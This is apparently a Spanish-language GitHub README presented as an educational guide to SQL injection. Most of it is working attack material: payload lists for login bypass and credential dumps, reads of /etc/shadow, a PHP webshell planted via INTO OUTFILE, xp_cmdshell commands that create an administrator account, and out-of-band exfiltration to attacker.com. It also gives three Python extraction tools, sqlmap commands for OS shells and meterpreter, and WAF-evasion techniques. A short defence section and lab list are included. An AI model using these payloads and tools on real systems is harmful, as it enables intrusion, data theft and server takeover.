<div align="center">

```
███████╗ ██████╗ ██╗         ██╗███╗   ██╗     ██╗███████╗ ██████╗████████╗██╗ ██████╗ ███╗   ██╗
██╔════╝██╔═══██╗██║         ██║████╗  ██║     ██║██╔════╝██╔════╝╚══██╔══╝██║██╔═══██╗████╗  ██║
███████╗██║   ██║██║         ██║██╔██╗ ██║     ██║█████╗  ██║        ██║   ██║██║   ██║██╔██╗ ██║
╚════██║██║▄▄ ██║██║         ██║██║╚██╗██║██   ██║██╔══╝  ██║        ██║   ██║██║   ██║██║╚██╗██║
███████║╚██████╔╝███████╗    ██║██║ ╚████║╚█████╔╝███████╗╚██████╗   ██║   ██║╚██████╔╝██║ ╚████║
╚══════╝ ╚══▀▀═╝ ╚══════╝    ╚═╝╚═╝  ╚═══╝ ╚════╝ ╚══════╝ ╚═════╝   ╚═╝   ╚═╝ ╚═════╝ ╚═╝  ╚═══╝
```

<img src="https://readme-typing-svg.demolab.com?font=Fira+Code&weight=700&size=22&duration=3000&pause=1000&color=FF0000&center=true&vCenter=true&width=700&lines=💉+SQL+Injection+%7C+Guía+Completa;Detection+·+Exploitation+·+Bypass;SQLMap+·+MITMProxy+·+Python+Tools;🔴+Solo+en+entornos+autorizados" alt="Typing SVG" />

<br/>

![SQL Injection](https://img.shields.io/badge/SQL-Injection-red?style=for-the-badge&logo=mysql&logoColor=white)
![Python](https://img.shields.io/badge/Python-3.9+-blue?style=for-the-badge&logo=python&logoColor=white)
![SQLMap](https://img.shields.io/badge/SQLMap-Automated-orange?style=for-the-badge)
![Level](https://img.shields.io/badge/Level-Intermediate%2FAdvanced-yellow?style=for-the-badge)
![License](https://img.shields.io/badge/License-Educational-green?style=for-the-badge)

<br/>

> ⚠️ **DISCLAIMER:** Este repositorio es **exclusivamente educativo**.  
> Usar estas técnicas sin autorización escrita es **ilegal**.  
> Practica únicamente en entornos propios o con permiso explícito.

</div>

---

## 📑 Tabla de Contenidos

- [¿Qué es SQL Injection?](#-qué-es-sql-injection)
- [Tipos de SQLi](#-tipos-de-sql-injection)
- [Cómo funciona](#-cómo-funciona-el-ataque)
- [Bases de datos vulnerables](#-bases-de-datos-objetivo)
- [Payloads esenciales](#-payloads-esenciales)
- [Explotación manual](#-explotación-manual-paso-a-paso)
- [Herramientas Python](#-herramientas-python)
- [SQLMap](#-sqlmap--automatización-total)
- [MITMProxy](#-mitmproxy--interceptación)
- [Bypass de WAF](#-bypass-de-waf)
- [Defensas](#-defensas-y-mitigación)
- [Labs de práctica](#-entornos-de-práctica)

---

## 💉 ¿Qué es SQL Injection?

SQL Injection (SQLi) es una de las vulnerabilidades web **más críticas y prevalentes** — posición **#3 en OWASP Top 10 2021**.

Ocurre cuando una aplicación **incluye input del usuario directamente en una query SQL** sin sanitizar, permitiendo al atacante manipular la lógica de la base de datos.

```sql
-- Código vulnerable (Python)
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"

-- Input del atacante: username = admin'--
-- Query resultante:
SELECT * FROM users WHERE username = 'admin'-- AND password = '...'
--                                          ^^
--                                     Todo esto queda comentado → bypass
```

### Impacto potencial

```
┌────────────────────────────────────────────────────────────┐
│  🔓  Bypass de autenticación      Login sin credenciales   │
│  📦  Dump de base de datos        Usuarios, contraseñas    │
│  🗑️  Modificar / borrar datos     DROP TABLE, UPDATE       │
│  💻  Ejecución de comandos OS     xp_cmdshell (MSSQL)      │
│  📁  Lectura de archivos          LOAD_FILE() (MySQL)       │
│  🔑  Escalación de privilegios    Root en la DB            │
└────────────────────────────────────────────────────────────┘
```

---

## 🔴 Tipos de SQL Injection

### 1️⃣ In-Band SQLi (la más común)

**Error-Based** — La respuesta de error de la DB revela información:
```sql
' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version())))-- -
-- Respuesta: XPATH syntax error: '~8.0.33-MySQL'
```

**UNION-Based** — Agrega resultados de otra query a la respuesta:
```sql
' UNION SELECT 1,2,3-- -
' UNION SELECT username, password, 3 FROM users-- -
```

---

### 2️⃣ Blind SQLi (sin respuesta visible)

**Boolean-Based** — Infiere datos comparando True/False:
```sql
-- Si el primer char del nombre de DB es 'a' → página normal
' AND SUBSTRING(database(),1,1)='a'-- -
' AND SUBSTRING(database(),1,1)='s'-- -   ← página cambia = 's'
```

**Time-Based** — Mide el tiempo de respuesta del servidor:
```sql
-- MySQL
' AND SLEEP(5)-- -                    ← 5 segundos de delay = vulnerable

-- MSSQL  
'; WAITFOR DELAY '0:0:5'-- -

-- PostgreSQL
'; SELECT pg_sleep(5)-- -

-- Oracle
' AND 1=1 AND dbms_pipe.receive_message('a',5)-- -
```

---

### 3️⃣ Out-of-Band SQLi (canal alternativo)

```sql
-- MySQL — DNS exfiltration
' UNION SELECT LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\x'))-- -

-- MSSQL — HTTP request
'; EXEC xp_cmdshell('curl http://attacker.com/?data='+@@version)-- -
```

---

## 🎯 Cómo Funciona el Ataque

```
APLICACIÓN WEB                    BASE DE DATOS
     │                                  │
     │  1. Usuario ingresa input        │
     │  ┌─────────────────────────┐     │
     │  │  ' OR '1'='1            │     │
     │  └─────────────────────────┘     │
     │                                  │
     │  2. App construye query sin      │
     │     sanitizar                    │
     │  ┌─────────────────────────────────────────────┐
     │  │ SELECT * FROM users WHERE user='' OR '1'='1'│
     │  └─────────────────────────────────────────────┘
     │                                  │
     │  3. DB ejecuta query             │
     │     manipulada                   │
     │                                  │
     │  4. Retorna TODOS los usuarios ←─┘
     │  
     ▼
  ATACANTE obtiene acceso
```

---

## 🗄️ Bases de Datos Objetivo

| DB | Versión | Función versión | Sleep | User actual |
|:---|:--------|:----------------|:------|:------------|
| **MySQL** | `SELECT @@version` | `VERSION()` | `SLEEP(5)` | `USER()` |
| **MSSQL** | `SELECT @@version` | `@@VERSION` | `WAITFOR DELAY '0:0:5'` | `SYSTEM_USER` |
| **PostgreSQL** | `SELECT version()` | `version()` | `pg_sleep(5)` | `current_user` |
| **Oracle** | `SELECT * FROM v$version` | `v$version` | `dbms_pipe.receive_message('a',5)` | `USER` |
| **SQLite** | `SELECT sqlite_version()` | `sqlite_version()` | N/A | N/A |

---

## 💣 Payloads Esenciales

### 🔑 Authentication Bypass
```sql
-- Clásicos
' OR '1'='1
' OR '1'='1'--
' OR '1'='1'/*
admin'--
admin' #
' OR 1=1--
') OR ('1'='1
'='
'LIKE'
'=0--+

-- Con comentarios avanzados
'/**/OR/**/1=1--
' OR/**/1=1--
'/*!OR*/1=1--
```

### 🔍 Reconocimiento de la estructura
```sql
-- Número de columnas (método ORDER BY)
' ORDER BY 1--    ← sin error
' ORDER BY 2--    ← sin error
' ORDER BY 5--    ← error = hay 4 columnas

-- Número de columnas (método UNION NULL)
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--   ← hasta que no haya error

-- Encontrar columnas con string
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--
```

### 📊 Extracción de datos (MySQL)
```sql
-- Listar todas las bases de datos
' UNION SELECT schema_name,2,3 FROM information_schema.schemata--

-- Listar tablas de una DB
' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema='victims_db'--

-- Listar columnas de una tabla
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'--

-- Dump de usuarios y contraseñas
' UNION SELECT username,password,3 FROM users--

-- Concatenar múltiples valores en una columna
' UNION SELECT CONCAT(username,':',password),2,3 FROM users--

-- Dump de múltiples filas como una sola
' UNION SELECT GROUP_CONCAT(username,':',password SEPARATOR ' | '),2,3 FROM users--
```

### 📁 Lectura de archivos (MySQL con FILE priv)
```sql
' UNION SELECT LOAD_FILE('/etc/passwd'),2,3--
' UNION SELECT LOAD_FILE('/etc/shadow'),2,3--
' UNION SELECT LOAD_FILE('/var/www/html/config.php'),2,3--
```

### 💾 Escritura de archivos (MySQL con FILE priv)
```sql
-- Escribir un webshell
' UNION SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php'--
-- Luego acceder: http://target.com/shell.php?cmd=whoami
```

### ⚡ Command Execution (MSSQL)
```sql
-- Habilitar xp_cmdshell
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE--
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE--

-- Ejecutar comandos
'; EXEC xp_cmdshell 'whoami'--
'; EXEC xp_cmdshell 'net user hacker Password123! /add'--
'; EXEC xp_cmdshell 'net localgroup administrators hacker /add'--
```

---

## 🧪 Explotación Manual Paso a Paso

### Paso 1 — Detectar el punto de inyección
```bash
# Test básico — buscar error o comportamiento diferente
https://target.com/page?id=1'
https://target.com/page?id=1"
https://target.com/page?id=1`
https://target.com/page?id=1)
https://target.com/page?id=1')
https://target.com/page?id=1--
https://target.com/page?id=1;--
```

### Paso 2 — Confirmar la vulnerabilidad
```sql
-- Boolean test: si ?id=1 muestra contenido y ?id=1 AND 1=2 no muestra → vulnerable
https://target.com/page?id=1 AND 1=1    ← contenido normal
https://target.com/page?id=1 AND 1=2    ← sin contenido = VULNERABLE
```

### Paso 3 — Determinar número de columnas
```sql
https://target.com/page?id=1 ORDER BY 1--
https://target.com/page?id=1 ORDER BY 2--
https://target.com/page?id=1 ORDER BY 3--   ← error aquí = 2 columnas
```

### Paso 4 — Encontrar columnas visibles
```sql
https://target.com/page?id=-1 UNION SELECT 'VISIBLE1','VISIBLE2'--
-- Si ves VISIBLE1 en la página → columna 1 es inyectable
```

### Paso 5 — Extraer información
```sql
-- Versión y usuario
https://target.com/page?id=-1 UNION SELECT version(),user()--

-- Base de datos actual
https://target.com/page?id=-1 UNION SELECT database(),2--

-- Tablas
https://target.com/page?id=-1 UNION SELECT GROUP_CONCAT(table_name),2 FROM information_schema.tables WHERE table_schema=database()--

-- Credenciales
https://target.com/page?id=-1 UNION SELECT GROUP_CONCAT(username,0x3a,password),2 FROM users--
```

---

## 🐍 Herramientas Python

### Detector básico de SQLi
```python
#!/usr/bin/env python3
"""SQL Injection Detector — kaleth4 / WOLVES TI"""

import requests
import sys

def check_sql_injection(url: str) -> None:
    payloads = [
        "'", '"', "';--", "')", 
        "' OR '1'='1", "' OR 1=1--",
        "1' AND SLEEP(3)--",          # Time-based check
        "' AND 1=CONVERT(int,@@version)--"  # MSSQL error
    ]
    
    # Baseline request
    baseline = requests.get(url, timeout=10)
    baseline_time = baseline.elapsed.total_seconds()
    baseline_len  = len(baseline.text)
    
    print(f"[*] Target: {url}")
    print(f"[*] Baseline: {baseline_len} bytes | {baseline_time:.2f}s\n")

    for payload in payloads:
        test_url = f"{url}{payload}"
        try:
            r = requests.get(test_url, timeout=15)
            time_diff = r.elapsed.total_seconds() - baseline_time
            len_diff  = abs(len(r.text) - baseline_len)

            # Error-based detection
            error_keywords = ["sql", "mysql", "sqlite", "postgresql",
                               "oracle", "syntax", "error", "exception",
                               "warning", "unterminated", "quoted"]
            has_error = any(kw in r.text.lower() for kw in error_keywords)
            
            # Time-based detection
            time_based = time_diff > 2.5
            
            # Length-based detection
            len_based = len_diff > 200

            if has_error or time_based or len_based:
                print(f"  [!] VULNERABLE → Payload: {payload}")
                if has_error:   print(f"      → Error detectado en respuesta")
                if time_based:  print(f"      → Time delay: +{time_diff:.2f}s")
                if len_based:   print(f"      → Diferencia contenido: {len_diff} bytes")
            else:
                print(f"  [-] {payload[:30]:<32} OK")
        except Exception as e:
            print(f"  [x] Error con payload {payload}: {e}")

if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "http://testphp.vulnweb.com/artists.php?artist="
    check_sql_injection(target)
```

### Extractor de datos via UNION (avanzado)
```python
#!/usr/bin/env python3
"""UNION-Based SQLi Data Extractor"""

import requests

class SQLiExtractor:
    def __init__(self, url: str, param: str, columns: int, vuln_col: int = 1):
        self.url      = url
        self.param    = param
        self.columns  = columns
        self.vuln_col = vuln_col
        self.session  = requests.Session()
        self.session.headers["User-Agent"] = "Mozilla/5.0"

    def _build_union(self, query: str) -> str:
        """Build UNION SELECT with correct number of columns."""
        cols = ["NULL"] * self.columns
        cols[self.vuln_col - 1] = query
        union = f"-1 UNION SELECT {','.join(cols)}-- -"
        return union

    def _send(self, payload: str) -> str:
        r = self.session.get(self.url, params={self.param: payload})
        return r.text

    def get_version(self) -> str:
        return self._send(self._build_union("version()"))

    def get_databases(self) -> str:
        q = "GROUP_CONCAT(schema_name SEPARATOR ', ') FROM information_schema.schemata"
        return self._send(self._build_union(q))

    def get_tables(self, database: str) -> str:
        q = f"GROUP_CONCAT(table_name SEPARATOR ', ') FROM information_schema.tables WHERE table_schema='{database}'"
        return self._send(self._build_union(q))

    def dump_users(self, table: str = "users") -> str:
        q = f"GROUP_CONCAT(username,0x3a,password SEPARATOR '<br>') FROM {table}"
        return self._send(self._build_union(q))

# Uso:
# ext = SQLiExtractor("http://target.com/page", "id", columns=3, vuln_col=2)
# print(ext.get_version())
# print(ext.get_databases())
```

### Blind Time-Based Extractor
```python
#!/usr/bin/env python3
"""Blind Time-Based SQLi — Extraer DB caracter por caracter"""

import requests
import string
import time

def blind_extract(url: str, payload_template: str, max_length: int = 30) -> str:
    """
    payload_template debe tener {pos} y {char} como placeholders.
    Ejemplo MySQL: "' AND SUBSTRING(database(),{pos},1)='{char}'-- -"
    """
    charset = string.ascii_lowercase + string.digits + "_@."
    result  = ""

    for pos in range(1, max_length + 1):
        found = False
        for char in charset:
            payload = payload_template.format(pos=pos, char=char)
            start   = time.time()
            requests.get(f"{url}{payload}", timeout=15)
            elapsed = time.time() - start

            if elapsed >= 4.5:  # threshold
                result += char
                print(f"\r  Extrayendo: {result}", end="", flush=True)
                found = True
                break
        if not found:
            break

    print()
    return result

# Ejemplo de uso:
# base_url = "http://target.com/page?id=1"
# template = "' AND IF(SUBSTRING(database(),{pos},1)='{char}',SLEEP(5),0)-- -"
# db_name = blind_extract(base_url, template)
# print(f"Base de datos: {db_name}")
```

---

## 🤖 SQLMap — Automatización Total

### Instalación
```bash
git clone https://github.com/sqlmapproject/sqlmap.git
cd sqlmap
python3 sqlmap.py --version
```

### Comandos esenciales

```bash
# ─── DETECCIÓN BÁSICA ─────────────────────────────────────────
sqlmap -u "http://target.com/page?id=1"
sqlmap -u "http://target.com/page?id=1" --batch     # Sin preguntas

# ─── NIVEL DE INTENSIDAD ──────────────────────────────────────
sqlmap -u "http://target.com/page?id=1" --level=5 --risk=3
#  level 1-5: 1=básico, 5=todos los tests
#  risk  1-3: 1=seguro, 3=agresivo (modifica datos)

# ─── POST REQUESTS ────────────────────────────────────────────
sqlmap -u "http://target.com/login" --data="user=admin&pass=test"
sqlmap -u "http://target.com/login" --data="user=admin&pass=test" -p user

# ─── CON COOKIES (sesión autenticada) ─────────────────────────
sqlmap -u "http://target.com/page?id=1" --cookie="PHPSESSID=abc123"

# ─── CON HEADERS ──────────────────────────────────────────────
sqlmap -u "http://target.com/page?id=1" --headers="X-Forwarded-For: 127.0.0.1"

# ─── ESPECIFICAR DB ───────────────────────────────────────────
sqlmap -u "http://target.com/page?id=1" --dbms=mysql
sqlmap -u "http://target.com/page?id=1" --dbms=mssql
sqlmap -u "http://target.com/page?id=1" --dbms=postgresql

# ─── ENUMERACIÓN ──────────────────────────────────────────────
sqlmap -u "http://target.com/page?id=1" --dbs              # listar DBs
sqlmap -u "http://target.com/page?id=1" -D victims_db --tables   # tablas
sqlmap -u "http://target.com/page?id=1" -D victims_db -T users --columns
sqlmap -u "http://target.com/page?id=1" -D victims_db -T users --dump
sqlmap -u "http://target.com/page?id=1" --dump-all          # dump total

# ─── EVASIÓN DE WAF ───────────────────────────────────────────
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment
sqlmap -u "http://target.com/page?id=1" --tamper=between,randomcase
sqlmap -u "http://target.com/page?id=1" --random-agent
sqlmap -u "http://target.com/page?id=1" --delay=2           # delay entre req

# ─── DESDE ARCHIVO BURP/REQUEST ───────────────────────────────
sqlmap -r request.txt --batch --dbs
# (request.txt = request copiado de Burp Suite)

# ─── SHELL Y EJECUCIÓN ────────────────────────────────────────
sqlmap -u "http://target.com/page?id=1" --os-shell    # shell del OS
sqlmap -u "http://target.com/page?id=1" --sql-shell   # shell SQL
sqlmap -u "http://target.com/page?id=1" --os-pwn      # meterpreter

# ─── PROXY (usar con Burp/MITMProxy) ─────────────────────────
sqlmap -u "http://target.com/page?id=1" --proxy="http://127.0.0.1:8080"

# ─── GUARDAR RESULTADOS ───────────────────────────────────────
sqlmap -u "http://target.com/page?id=1" --output-dir=./resultados
```

### Tamper scripts más útiles

| Tamper | Descripción | Evade |
|:-------|:------------|:------|
| `space2comment` | `SELECT/**/1` en lugar de `SELECT 1` | Filtros de espacio |
| `between` | `1 BETWEEN 0 AND 2` en lugar de `1` | Filtros `>` `<` |
| `randomcase` | `SeLeCt` random | Case-sensitive filters |
| `base64encode` | Encoda payload en base64 | Filtros de texto |
| `charencode` | URL-encode cada carácter | WAF básicos |
| `charunicodeencode` | Unicode encode | WAF avanzados |
| `equaltolike` | `=` → `LIKE` | Filtros de `=` |
| `modsecurityversioned` | Comentarios versionados MySQL | ModSecurity |
| `apostrophemask` | `'` → `%EF%BC%87` | Filtros de comilla |

```bash
# Combinar múltiples tampers
sqlmap -u "http://target.com/?id=1" --tamper="space2comment,between,randomcase" --batch
```

---

## 🔍 MITMProxy — Interceptación

```bash
# Instalar
pip install mitmproxy

# Iniciar proxy (puerto 8080)
mitmproxy --listen-port 8080

# Modo headless (guardar todo a archivo)
mitmdump -w captured_traffic.bin

# Filtrar solo POST requests
mitmdump -w posts.bin "request.method == 'POST'"

# Convertir captura a requests para SQLMap
mitmdump -r captured_traffic.bin -w requests.txt

# Usar con SQLMap
sqlmap -r requests.txt --batch --dbs
```

### Flujo completo MITMProxy + SQLMap

```
Browser ──→ MITMProxy :8080 ──→ Target Web App
              │
              ▼ captura requests
         captured.bin
              │
              ▼ convierte
         request.txt
              │
              ▼ analiza
         SQLMap -r request.txt --dbs
              │
              ▼
         credenciales, datos, shell
```

---

## 🛡️ Bypass de WAF

### Técnicas de evasión

```sql
-- ─── COMENTARIOS COMO ESPACIOS ──────────────────────────────
SELECT/**/username/**/FROM/**/users
SELECT/*!*/username/*!*/FROM/*!*/users
SEL/**/ECT username FROM users   ← fragmentación de keywords

-- ─── ENCODING ────────────────────────────────────────────────
-- URL encoding
%27%20OR%20%271%27%3D%271    → ' OR '1'='1
-- Double URL encoding  
%2527                         → %27 → '
-- Unicode
ʼ (U+02BC) en lugar de '

-- ─── CASE MIXING ─────────────────────────────────────────────
SeLeCt UsErNaMe FrOm UsErS
sElEcT * fRoM uSeRs WhErE '1'='1

-- ─── EQUIVALENCIAS ───────────────────────────────────────────
-- OR equivalentes
|| (pipe doble en Oracle/PostgreSQL)
OR     → ||
AND    → &&

-- Equals equivalentes  
= → LIKE → REGEXP → BETWEEN x AND x

-- Espacio equivalentes
%09 (tab), %0a (newline), %0d (CR), %0b (vertical tab)
SELECT%09username%0aFROM%0dusers

-- ─── FUNCIONES ALTERNATIVAS ──────────────────────────────────
SUBSTRING()  → SUBSTR() → MID()
CHAR(65)     → en lugar de 'A'
CONCAT(0x61) → en lugar de 'a'
0x61646d696e → hex de 'admin'
```

### Herramientas de bypass automatizado
```bash
# SQLMap con WAF evasion completo
sqlmap -u "http://target.com/?id=1" \
  --tamper="apostrophemask,between,bluecoat,charencode,charunicodeencode,equaltolike,greatest,halfversionedmorekeywords,ifnull2ifisnull,modsecurityversioned,modsecurityzeroversioned,multiplespaces,nonrecursiveordunion,percentage,randomcase,securesphere,sp_password,space2comment,space2hash,space2morehash,space2mssqlblank,space2mysqldash,space2plus,space2randomblank,unionalltounion,unmagicquotes,versionedkeywords,versionedmorekeywords,xforwardedfor" \
  --random-agent --delay=1 --batch
```

---

## 🔒 Defensas y Mitigación

### ✅ Código seguro — Queries parametrizadas

```python
# ─── PYTHON + SQLITE (VULNERABLE) ────────────────────────────
def login_vulnerable(username, password):
    query = f"SELECT * FROM users WHERE username = '{username}'"
    cursor.execute(query)  # ← PELIGROSO

# ─── PYTHON + SQLITE (SEGURO) ─────────────────────────────────
def login_safe(username, password):
    query = "SELECT * FROM users WHERE username = ? AND password = ?"
    cursor.execute(query, (username, password))  # ← Parametrizado

# ─── PYTHON + MYSQL (SEGURO) ──────────────────────────────────
def login_mysql(username, password):
    query = "SELECT * FROM users WHERE username = %s AND password = %s"
    cursor.execute(query, (username, password))

# ─── PYTHON + SQLALCHEMY ORM (MEJOR OPCIÓN) ──────────────────
user = db.session.query(User).filter_by(username=username).first()
```

### Defensa en profundidad

```
┌─────────────────────────────────────────────────────────────────┐
│  CAPA 1 — INPUT VALIDATION                                       │
│    • Whitelist de caracteres permitidos                          │
│    • Validar tipo, longitud, formato                             │
│    • Rechazar input con SQL metacaracteres                       │
├─────────────────────────────────────────────────────────────────┤
│  CAPA 2 — PREPARED STATEMENTS                                    │
│    • Queries parametrizadas siempre                              │
│    • ORMs (SQLAlchemy, Django ORM, Hibernate)                    │
│    • Stored procedures con parámetros                            │
├─────────────────────────────────────────────────────────────────┤
│  CAPA 3 — LEAST PRIVILEGE                                        │
│    • Usuario DB solo con permisos necesarios                     │
│    • Sin FILE, EXECUTE, DROP para la app                        │
│    • Usuarios separados por función                              │
├─────────────────────────────────────────────────────────────────┤
│  CAPA 4 — WAF                                                    │
│    • ModSecurity + OWASP Core Rule Set                           │
│    • Cloudflare WAF, AWS WAF                                     │
├─────────────────────────────────────────────────────────────────┤
│  CAPA 5 — MONITOREO                                              │
│    • Detectar queries anómalas                                    │
│    • Alertas en errores SQL frecuentes                           │
│    • Rate limiting en parámetros                                 │
└─────────────────────────────────────────────────────────────────┘
```

---

## 🧪 Entornos de Práctica (Legales)

| Plataforma | URL | Nivel |
|:-----------|:----|:------|
| **DVWA** | dvwa.co.uk (instalar local) | Beginner → Expert |
| **HackTheBox** | hackthebox.com | Intermediate+ |
| **TryHackMe** | tryhackme.com | Beginner+ |
| **WebGoat** | owasp.org/WebGoat | Beginner |
| **bWAPP** | itsecgames.com | Beginner |
| **PentesterLab** | pentesterlab.com | All levels |
| **PortSwigger Labs** | portswigger.net/web-security | All levels |
| **VulnHub** | vulnhub.com | Advanced |

```bash
# Configurar DVWA con Docker (lab local)
docker run --rm -it -p 80:80 vulnerables/web-dvwa
# → http://localhost/
# → Login: admin / password
# → Security Level: Low (para empezar)
```

---

## 📚 Recursos adicionales

```
📖 LECTURA RECOMENDADA
   ├── OWASP SQLi Prevention Cheat Sheet
   ├── PortSwigger SQL Injection Learning Path
   ├── The Web Application Hacker's Handbook
   └── Hacking: The Art of Exploitation

🎯 CERTIFICACIONES RELACIONADAS
   ├── eJPT (eLearnSecurity) ← recomendado empezar
   ├── CEH (EC-Council)
   ├── OSCP (Offensive Security)
   └── BSCP (PortSwigger — Web Security)

🛠️ HERRAMIENTAS COMPLEMENTARIAS
   ├── Burp Suite (intercept y modificar requests)
   ├── SQLMap (automatización)
   ├── MITMProxy (intercept HTTPS)
   ├── Gobuster (enumerar directorios)
   └── Nikto (scanner de vulnerabilidades web)
```

---

<div align="center">

## ⚠️ Aviso Legal

```
Este repositorio contiene información para FINES EDUCATIVOS únicamente.
El uso de estas técnicas contra sistemas sin autorización explícita
es ilegal bajo la mayoría de legislaciones internacionales.

Colombia: Ley 1273 de 2009 — delitos informáticos
Pena: 48 a 96 meses de prisión + multas

PRACTICA SOLO EN:
✓ Tu propio entorno de laboratorio
✓ Plataformas de práctica (HackTheBox, TryHackMe)
✓ Con autorización escrita del propietario
```

---

**Made with ❤️ by [kaleth4](https://github.com/kaleth4) | WOLVES TI**

![kaleth4](https://img.shields.io/badge/GitHub-kaleth4-181717?style=flat-square&logo=github)
![Cybersecurity](https://img.shields.io/badge/Cybersecurity-Analyst_Jr.-red?style=flat-square)
![Colombia](https://img.shields.io/badge/Colombia-🇨🇴-yellow?style=flat-square)

</div>
